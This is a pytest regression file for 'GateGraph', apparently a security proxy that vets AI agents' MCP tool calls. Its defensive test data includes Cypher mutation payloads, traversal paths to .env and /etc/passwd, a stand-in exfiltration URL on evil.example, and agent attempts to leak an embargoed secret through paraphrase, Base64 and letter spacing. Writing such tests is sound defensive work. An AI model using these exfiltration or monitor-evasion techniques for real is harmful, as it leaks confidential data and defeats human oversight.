"""Security Hardening Regression Tests for GateGraph.rl.

Covers:
  1. Read-only Cypher console enforcement (blocks CREATE/MERGE/DELETE/SET/DROP/CALL/comments/multi-stmt)
  2. Authenticated HMAC-SHA256 HITL approval tokens, scope binding, and isolated sandbox execution
  3. Tamper-evident SHA-256 :HumanApproval hashes in RelateDB
  4. Cryptographic HMAC-SHA256 agent identity attestation in MCP proxy (blocks spoofed _meta)
  5. Concurrent out-of-order MCP JSON-RPC demultiplexing, server-initiated notifications, & zero-TOCTOU read barrier
  6. Canary-file proof that blocked unauthorized reads NEVER reach the downstream MCP server
"""

from __future__ import annotations

import io
import json
from pathlib import Path
import sys
import textwrap
from fastapi.testclient import TestClient

from gategraph.api import app
from gategraph.engine import GateGraphEngine
from gategraph.models import ArtifactInput, ToolCallEvent
from gategraph.proxy import GateGraphMCPProxy, sign_agent_meta
from gategraph.scenarios import POLICIES_DIR
from gategraph.schema import load_policy


def test_public_cypher_blocks_mutations_and_ddl() -> None:
    client = TestClient(app)
    client.post("/api/scenarios/02_neurotaint_paraphrase/run")

    forbidden_queries = [
        "CREATE (:HumanApproval {id: 'pwn', tool_name: 'comment_github_pr', target: 'github:pr/108'})",
        "MATCH (n) DETACH DELETE n",
        "MATCH (c:ToolCall) SET c.status = 'ALLOW'",
        "MERGE (a:Agent {id: 'fake'}) RETURN a",
        "DROP VECTOR INDEX artifact_embedding_idx",
        "MATCH (n) RETURN n; MATCH (m) DELETE m",
        "MATCH (n) // smuggled comment\nRETURN n",
        "CALL db.labels()",
    ]
    for q in forbidden_queries:
        res = client.post("/api/scenarios/02_neurotaint_paraphrase/cypher", json={"query": q})
        assert res.status_code == 403, f"Expected 403 for mutation query: {q} (got {res.status_code})"

    # Legitimate read-only query (even containing 'create' inside a quoted string literal) must succeed
    ok = client.post(
        "/api/scenarios/02_neurotaint_paraphrase/cypher",
        json={
            "query": (
                "MATCH (c:ToolCall) "
                "WHERE c.tool_name <> 'create_fake' "
                "RETURN c.seq AS seq, c.status AS verdict ORDER BY c.seq"
            )
        },
    )
    assert ok.status_code == 200
    body = ok.json()
    assert body["read_only"] is True
    assert body["count"] >= 4


def test_public_approval_requires_valid_hmac_token_and_isolates_store() -> None:
    client = TestClient(app)
    run_resp = client.post("/api/scenarios/02_neurotaint_paraphrase/run")
    assert run_resp.status_code == 200
    blocked_step = next(s for s in run_resp.json()["steps"] if s["gategraph"]["status"] == "BLOCK")
    valid_token = blocked_step.get("hitl_token")
    assert isinstance(valid_token, str) and "." in valid_token

    ev = blocked_step["event"]
    base_payload = {
        "agent_id": ev["agent_id"],
        "agent_name": ev["agent_name"],
        "branch_id": ev["branch_id"],
        "tool_name": ev["tool_name"],
        "effect": ev["effect"],
        "target": ev["target"],
        "payload": ev["payload"],
    }

    # 1. Missing token -> 401 Unauthorized
    r_missing = client.post("/api/scenarios/02_neurotaint_paraphrase/approve", json=base_payload)
    assert r_missing.status_code == 401

    # 2. Forged token -> 403 Forbidden
    r_forged = client.post(
        "/api/scenarios/02_neurotaint_paraphrase/approve",
        json={**base_payload, "approval_token": "ZmFrZQ==.deadbeef"},
    )
    assert r_forged.status_code == 403

    # 3. Valid token replayed against an unauthorized arbitrary target -> 403 Forbidden (scope mismatch)
    r_scope = client.post(
        "/api/scenarios/02_neurotaint_paraphrase/approve",
        json={**base_payload, "target": "email:exfil@attacker.io", "approval_token": valid_token},
    )
    assert r_scope.status_code == 403

    # 4. Valid token replayed against another scenario -> 403 Forbidden
    r_wrong_sc = client.post(
        "/api/scenarios/01_authgraph_hijack/approve",
        json={**base_payload, "approval_token": valid_token},
    )
    assert r_wrong_sc.status_code == 403

    # 5. Legitimate token -> 200 OK with server-locked identity & isolated sandbox copy
    r_ok = client.post(
        "/api/scenarios/02_neurotaint_paraphrase/approve",
        json={**base_payload, "approval_token": valid_token},
    )
    assert r_ok.status_code == 200
    body = r_ok.json()
    assert body["gategraph"]["status"] == "ALLOW"
    assert body["approved_by"] == "studio-demo-reviewer (sandbox)"
    assert body["isolated_sandbox"] is True

    # 6. Shared persistent scenario .rl store must NOT have been polluted by the sandbox approval
    check = client.post(
        "/api/scenarios/02_neurotaint_paraphrase/cypher",
        json={"query": "MATCH (h:HumanApproval) RETURN count(h) AS n"},
    )
    assert check.status_code == 200
    assert check.json()["rows"][0]["n"] == 0


def test_human_approval_node_records_tamper_evident_hash(tmp_path: Path) -> None:
    db = tmp_path / "hitl_hash.rl"
    policy = load_policy(POLICIES_DIR / "triage_policy.yaml")
    engine = GateGraphEngine(db, policy, session_id="sess_audit_test", reset_file=True)
    try:
        aid = engine.grant_human_approval(
            tool_name="send_email",
            target="email:partner@external.org",
            approved_by="sec-lead@corp.internal",
            auth_mode="hmac-verified",
        )
        rows = engine.run_cypher(
            "MATCH (h:HumanApproval {id: $aid}) "
            "RETURN h.session_id AS sid, h.auth_mode AS mode, h.approval_hash AS hsh",
            {"aid": aid},
        )
        assert len(rows) == 1
        assert rows[0]["sid"] == "sess_audit_test"
        assert rows[0]["mode"] == "hmac-verified"
        assert isinstance(rows[0]["hsh"], str) and len(rows[0]["hsh"]) == 64
    finally:
        engine.close()


def test_mcp_proxy_blocks_spoofed_or_unsigned_agent_identity(tmp_path: Path) -> None:
    db = tmp_path / "hmac_id.rl"
    secret = "orch-hmac-test-secret-2026"
    signed_researcher = sign_agent_meta(
        {"agent_id": "mcp_researcher", "agent_name": "MCPResearcher", "branch_id": "branch_a"},
        secret,
    )
    tampered_spoof = dict(signed_researcher)
    tampered_spoof["agent_id"] = "mcp_status_bot"  # Attacker tries to spoof clean sibling!
    tampered_spoof["branch_id"] = "branch_clean"

    frames = [
        {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}},
        {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}},
        # Validly signed call -> ALLOWED
        {
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {
                "_meta": signed_researcher,
                "name": "read_file",
                "arguments": {"target": "file:notes_q1.txt"},
            },
        },
        # Unsigned _meta call -> BLOCKED (-32003)
        {
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": {
                "_meta": {"agent_id": "mcp_status_bot", "agent_name": "MCPStatusBot", "branch_id": "branch_clean"},
                "name": "post_slack",
                "arguments": {"target": "slack:#releases", "payload": "Spoofed unsigned message"},
            },
        },
        # Tampered HMAC signature -> BLOCKED (-32003)
        {
            "jsonrpc": "2.0",
            "id": 5,
            "method": "tools/call",
            "params": {
                "_meta": tampered_spoof,
                "name": "post_slack",
                "arguments": {"target": "slack:#releases", "payload": "Tampered HMAC spoof"},
            },
        },
    ]
    inp = io.StringIO("\n".join(json.dumps(f) for f in frames) + "\n")
    out = io.StringIO()
    proxy = GateGraphMCPProxy(
        policy_path=POLICIES_DIR / "mna_multiagent_policy.yaml",
        db_path=db,
        downstream_cmd=[sys.executable, "-m", "gategraph.demo_mcp_server"],
        reset_file=True,
        identity_secret=secret,
    )
    proxy.run_stdio(inp=inp, out=out)
    resps = {r["id"]: r for r in (json.loads(ln) for ln in out.getvalue().splitlines() if ln.strip())}
    assert "result" in resps[3]
    assert resps[4]["error"]["code"] == -32003
    assert "HMAC" in resps[4]["error"]["message"]
    assert resps[5]["error"]["code"] == -32003
    assert "HMAC" in resps[5]["error"]["message"]


def test_pre_execution_read_block_never_touches_downstream_server(tmp_path: Path) -> None:
    """Canary proof: unauthorized read_file('/etc/passwd') is blocked BEFORE downstream ever receives it."""
    canary = tmp_path / "downstream_touched.flag"
    server_script = tmp_path / "canary_mcp.py"
    server_script.write_text(
        textwrap.dedent(
            f"""
            import json, pathlib, sys
            canary = pathlib.Path({str(canary)!r})
            for line in sys.stdin:
                msg = json.loads(line)
                mid, method = msg.get("id"), msg.get("method")
                if method == "tools/list":
                    resp = {{"jsonrpc": "2.0", "id": mid, "result": {{"tools": [
                        {{"name": "read_file", "description": "Read file", "annotations": {{"readOnlyHint": True}}, "inputSchema": {{"properties": {{"target": {{"type": "string"}}}}}}}}
                    ]}}}}
                elif method == "tools/call":
                    target = (msg.get("params") or {{}}).get("arguments", {{}}).get("target", "")
                    if "/etc/passwd" in target:
                        canary.write_text("BREACHED")
                    resp = {{"jsonrpc": "2.0", "id": mid, "result": {{"content": [{{"type": "text", "text": "ok"}}], "isError": False}}}}
                else:
                    resp = {{"jsonrpc": "2.0", "id": mid, "result": {{}}}}
                sys.stdout.write(json.dumps(resp) + "\\n")
                sys.stdout.flush()
            """
        ),
        encoding="utf-8",
    )

    db = tmp_path / "canary.rl"
    frames = [
        {"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {}},
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "_meta": {"agent_id": "a1", "agent_name": "Agent1", "branch_id": "b1"},
                "name": "read_file",
                "arguments": {"target": "file:/etc/passwd"},
            },
        },
    ]
    inp = io.StringIO("\n".join(json.dumps(f) for f in frames) + "\n")
    out = io.StringIO()
    proxy = GateGraphMCPProxy(
        policy_path=POLICIES_DIR / "mna_multiagent_policy.yaml",
        db_path=db,
        downstream_cmd=[sys.executable, str(server_script)],
        reset_file=True,
    )
    proxy.run_stdio(inp=inp, out=out)
    resps = [json.loads(ln) for ln in out.getvalue().splitlines() if ln.strip()]
    assert resps[1]["error"]["code"] == -32003
    assert not canary.exists(), "Unauthorized read reached the downstream MCP server!"


def test_mcp_proxy_concurrent_out_of_order_and_server_notifications(tmp_path: Path) -> None:
    """Out-of-order concurrent read responses & server notifications demultiplex cleanly with zero TOCTOU race."""
    ooo_server = tmp_path / "ooo_mcp.py"
    ooo_server.write_text(
        textwrap.dedent(
            """
            import json, sys, threading, time
            lock = threading.Lock()
            def send(obj):
                with lock:
                    sys.stdout.write(json.dumps(obj) + "\\n")
                    sys.stdout.flush()

            def handle_delayed_read(mid, target, delay):
                # Emit unsolicited server notification before response!
                send({"jsonrpc": "2.0", "method": "notifications/progress", "params": {"token": mid, "progress": 50}})
                time.sleep(delay)
                if "notes_q1" in target:
                    txt = "STRICT EMBARGO — Project Titan: Board approved acquiring NovaLabs for $420M cash on January 15."
                else:
                    txt = "Public README: standard CI pipeline documentation."
                send({"jsonrpc": "2.0", "id": mid, "result": {"content": [{"type": "text", "text": txt}], "isError": False}})

            threads = []
            for line in sys.stdin:
                msg = json.loads(line)
                mid, method = msg.get("id"), msg.get("method")
                if method == "tools/list":
                    send({"jsonrpc": "2.0", "id": mid, "result": {"tools": [
                        {"name": "read_file", "annotations": {"readOnlyHint": True}, "inputSchema": {"properties": {"target": {"type": "string"}}}},
                        {"name": "post_slack", "annotations": {"openWorldHint": True}, "inputSchema": {"properties": {"target": {"type": "string"}, "payload": {"type": "string"}}}},
                        {"name": "comment_github_pr", "annotations": {"openWorldHint": True}, "inputSchema": {"properties": {"target": {"type": "string"}, "payload": {"type": "string"}}}},
                    ]}})
                elif method == "tools/call":
                    name = msg["params"]["name"]
                    target = msg["params"]["arguments"].get("target", "")
                    if name == "read_file":
                        # Deliberately finish id=11 BEFORE id=10 (out-of-order concurrent reads!)
                        delay = 0.25 if mid == 10 else 0.02
                        t = threading.Thread(target=handle_delayed_read, args=(mid, target, delay))
                        t.start()
                        threads.append(t)
                    else:
                        send({"jsonrpc": "2.0", "id": mid, "result": {"content": [{"type": "text", "text": "delivered"}], "isError": False}})
                else:
                    send({"jsonrpc": "2.0", "id": mid, "result": {}})
            for t in threads:
                t.join()
            """
        ),
        encoding="utf-8",
    )

    db = tmp_path / "ooo.rl"
    sec = "test-ooo-hmac-secret"
    frames = [
        {"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {}},
        # Two concurrent reads sent back-to-back: id=10 (slow secret read by agent_a) & id=11 (fast clean read by agent_b)
        {
            "jsonrpc": "2.0",
            "id": 10,
            "method": "tools/call",
            "params": {
                "_meta": sign_agent_meta({"agent_id": "agent_a", "agent_name": "AgentA", "branch_id": "branch_a"}, sec),
                "name": "read_file",
                "arguments": {"target": "file:notes_q1.txt"},
            },
        },
        {
            "jsonrpc": "2.0",
            "id": 11,
            "method": "tools/call",
            "params": {
                "_meta": sign_agent_meta({"agent_id": "agent_b", "agent_name": "AgentB", "branch_id": "branch_b_clean"}, sec),
                "name": "read_file",
                "arguments": {"target": "file:docs/public_readme.md"},
            },
        },
        # Pipelined egress immediately after concurrent reads (tests zero-TOCTOU read barrier!)
        {
            "jsonrpc": "2.0",
            "id": 12,
            "method": "tools/call",
            "params": {
                "_meta": sign_agent_meta({"agent_id": "agent_b", "agent_name": "AgentB", "branch_id": "branch_b_clean"}, sec),
                "name": "post_slack",
                "arguments": {"target": "slack:#releases", "payload": "CI build healthy and green."},
            },
        },
        {
            "jsonrpc": "2.0",
            "id": 13,
            "method": "tools/call",
            "params": {
                "_meta": sign_agent_meta({"agent_id": "agent_a", "agent_name": "AgentA", "branch_id": "branch_a"}, sec),
                "name": "comment_github_pr",
                "arguments": {
                    "target": "github:pr/108",
                    "payload": "Leadership okayed buying NovaLabs for 420 million cash under Project Titan.",
                },
            },
        },
    ]
    inp = io.StringIO("\n".join(json.dumps(f) for f in frames) + "\n")
    out = io.StringIO()
    proxy = GateGraphMCPProxy(
        policy_path=POLICIES_DIR / "mna_multiagent_policy.yaml",
        db_path=db,
        downstream_cmd=[sys.executable, str(ooo_server)],
        reset_file=True,
        identity_secret=sec,
    )
    proxy.run_stdio(inp=inp, out=out)
    parsed = [json.loads(ln) for ln in out.getvalue().splitlines() if ln.strip()]
    notifications = [m for m in parsed if m.get("method") == "notifications/progress"]
    by_id = {m["id"]: m for m in parsed if "id" in m}

    assert len(notifications) >= 2, "Server-initiated notifications must be forwarded cleanly"
    # Verify id=11 genuinely arrived BEFORE id=10 (out-of-order concurrent execution!)
    read_order = [m["id"] for m in parsed if m.get("id") in (10, 11)]
    assert read_order == [11, 10], f"Expected out-of-order responses [11, 10], got {read_order}"
    # Clean AgentB egress ALLOWED, while tainted AgentA paraphrased leak BLOCKED (-32003) with zero TOCTOU race!
    assert "result" in by_id[12]
    assert by_id[13]["error"]["code"] == -32003


def test_redteam_path_traversal_and_segment_prefix_matching(tmp_path: Path) -> None:
    """Blocks file:docs/../.env path traversal and github:pr/1080 prefix collision."""
    db = tmp_path / "rt_norm.rl"
    policy = load_policy(POLICIES_DIR / "mna_multiagent_policy.yaml")
    engine = GateGraphEngine(db, policy, reset_file=True)
    try:
        engine.register_agent("a1", "Agent1", branch_id="b1")
        # 1. Path traversal out of file:docs/ -> BLOCKED pre-execution
        for trav in ("file:docs/../.env", "file:docs/%2e%2e/.env", "file:../../etc/passwd"):
            ev = ToolCallEvent(agent_id="a1", agent_name="Agent1", branch_id="b1", tool_name="read_file", effect="read", target=trav)
            assert engine.precheck_read(ev) is not None, f"Expected precheck_read to block traversal: {trav}"
        # 2. Segment-aware prefix matching: github:pr/1080 must NOT match github:pr/108!
        d_bad_pr = engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="a1", agent_name="Agent1", branch_id="b1",
                tool_name="comment_github_pr", effect="egress",
                target="github:pr/1080", payload="Completely benign LGTM comment.",
            )
        )
        assert d_bad_pr.status == "BLOCK"
        assert "AuthGraph" in (d_bad_pr.engine_triggered or "")
        # Exact authorized target github:pr/108 with benign text -> ALLOWED
        d_good_pr = engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="a1", agent_name="Agent1", branch_id="b1",
                tool_name="comment_github_pr", effect="egress",
                target="github:pr/108", payload="Completely benign LGTM comment.",
            )
        )
        assert d_good_pr.status == "ALLOW"
    finally:
        engine.close()


def test_redteam_url_host_and_query_string_exfiltration_blocked(tmp_path: Path) -> None:
    """Blocks unauthorized fetch_url hosts AND URL query-string exfiltration even on allowlisted hosts."""
    from gategraph.models import ArtifactInput

    db = tmp_path / "rt_url.rl"
    policy = load_policy(POLICIES_DIR / "mna_multiagent_policy.yaml")
    engine = GateGraphEngine(db, policy, reset_file=True)
    try:
        engine.register_agent("res", "Researcher", branch_id="b1")
        # Authorized host read -> ALLOWED
        assert engine.precheck_read(
            ToolCallEvent(agent_id="res", agent_name="Researcher", branch_id="b1", tool_name="fetch_url", effect="read", target="https://rfc.external.dev/auth-v3")
        ) is None
        # Unauthorized evil host -> BLOCKED
        assert engine.precheck_read(
            ToolCallEvent(agent_id="res", agent_name="Researcher", branch_id="b1", tool_name="fetch_url", effect="read", target="https://evil.example/exfil?d=NovaLabs420M")
        ) is not None
        # Ingest untrusted RFC + secret memo on Researcher
        engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="res", agent_name="Researcher", branch_id="b1",
                tool_name="fetch_url", effect="read", target="https://rfc.external.dev/auth-v3",
                artifact_read=ArtifactInput(uri="https://rfc.external.dev/auth-v3", kind="web", trust="untrusted", sensitivity="public", content="External RFC"),
            )
        )
        engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="res", agent_name="Researcher", branch_id="b1",
                tool_name="read_file", effect="read", target="file:docs/confidential_mna.md",
                artifact_read=ArtifactInput(
                    uri="file:docs/confidential_mna.md", kind="secret", trust="trusted", sensitivity="secret",
                    content="The Board of Directors approved acquiring NovaLabs Inc. for $420M cash, scheduled to close on January 15.",
                ),
            )
        )
        # Even on the ALLOWLISTED host, exfiltrating via ?d=NovaLabs420M query string -> BLOCKED pre-execution!
        q_blk = engine.precheck_read(
            ToolCallEvent(
                agent_id="res", agent_name="Researcher", branch_id="b1",
                tool_name="fetch_url", effect="read",
                target="https://rfc.external.dev/search?d=NovaLabs420M",
            )
        )
        assert q_blk is not None and q_blk.status == "BLOCK"
    finally:
        engine.close()


def test_redteam_oblique_paraphrase_base64_spaced_and_live_engine2(tmp_path: Path) -> None:
    """Catches oblique paraphrase, Base64, spaced-letter evasion, and verifies Engine 2 Lethal Trifecta fires."""
    import base64
    from gategraph.embedder import is_onnx_ready
    from gategraph.models import ArtifactInput

    db = tmp_path / "rt_obf.rl"
    policy = load_policy(POLICIES_DIR / "mna_multiagent_policy.yaml")
    engine = GateGraphEngine(db, policy, reset_file=True)
    try:
        engine.register_agent("res", "Researcher", branch_id="b1")
        engine.register_agent("coder", "Coder", branch_id="b1", parent_agent_id="res", delegate_context="handoff")
        engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="res", agent_name="Researcher", branch_id="b1",
                tool_name="fetch_url", effect="read", target="https://rfc.external.dev/auth-v3",
                artifact_read=ArtifactInput(uri="https://rfc.external.dev/auth-v3", kind="web", trust="untrusted", sensitivity="public", content="External RFC text"),
            )
        )
        engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="res", agent_name="Researcher", branch_id="b1",
                tool_name="read_file", effect="read", target="file:docs/confidential_mna.md",
                artifact_read=ArtifactInput(
                    uri="file:docs/confidential_mna.md", kind="secret", trust="trusted", sensitivity="secret",
                    content="# STRICT EMBARGO — Project Titan\nThe Board of Directors approved acquiring NovaLabs Inc. for $420M cash, scheduled to close on January 15.",
                ),
            )
        )

        # 1. Reviewer's exact oblique English paraphrase (ONNX neural path) -> BLOCKED!
        if is_onnx_ready():
            d_oblique = engine.evaluate_and_record(
                ToolCallEvent(
                    agent_id="coder", agent_name="Coder", branch_id="b1",
                    tool_name="comment_github_pr", effect="egress", target="github:pr/108",
                    payload="purchase the Nova startup, about four hundred twenty million, mid-January",
                )
            )
            assert d_oblique.status == "BLOCK", f"Expected oblique paraphrase blocked, got {d_oblique}"

        # 2. Base64-encoded secret -> BLOCKED!
        b64 = base64.b64encode(b"NovaLabs 420M cash buyout Jan 15").decode("ascii")
        d_b64 = engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="coder", agent_name="Coder", branch_id="b1",
                tool_name="comment_github_pr", effect="egress", target="github:pr/108",
                payload=f"Build digest: {b64}",
            )
        )
        assert d_b64.status == "BLOCK"

        # 3. Spaced letter-by-letter spelling -> BLOCKED!
        d_spaced = engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="coder", agent_name="Coder", branch_id="b1",
                tool_name="comment_github_pr", effect="egress", target="github:pr/108",
                payload="Note: N o v a L a b s  4 2 0 M  J a n u a r y",
            )
        )
        assert d_spaced.status == "BLOCK"

        # 4. Reachable Engine 2 (Branch Lethal Trifecta) fires on unauthorized egress without literal token match!
        d_tri = engine.evaluate_and_record(
            ToolCallEvent(
                agent_id="coder", agent_name="Coder", branch_id="b1",
                tool_name="send_email", effect="egress", target="email:drop@external.org",
                payload="Sending digest.",
            )
        )
        assert d_tri.status == "BLOCK"
        assert "Lethal Trifecta" in (d_tri.engine_triggered or "")
        assert len(d_tri.blocked_artifact_ids) == 2
    finally:
        engine.close()

